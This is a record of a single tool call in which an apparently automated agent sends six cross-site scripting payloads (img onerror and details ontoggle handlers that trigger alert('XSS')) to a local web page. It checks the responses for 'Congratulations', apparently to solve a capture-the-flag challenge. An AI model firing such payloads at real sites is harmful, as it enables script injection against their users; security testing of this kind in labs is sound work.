# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"Congratulations","max-body-size":200,"max-requests":10,"query":{"name":"{{params(p)}}"},"url":"http://127.0.0.1:32960/page","variables":{"p":["\u003cimg src=x onerror=\"alert(String.fromCharCode(88,83,83))\"\u003e","\u003cimg src=x onerror=alert(`XSS`)\u003e","\u003cimg src=x onerror=alert(/XSS/)\u003e","\u003cdetails open ontoggle=\"alert(String.fromCharCode(88,83,83))\"\u003e","\u003cimg src=x onerror=alert(1)\u003e","\u003cdetails open ontoggle=alert(`XSS`)\u003e"]}},"identifier":"batch_quoted_handlers"}
```

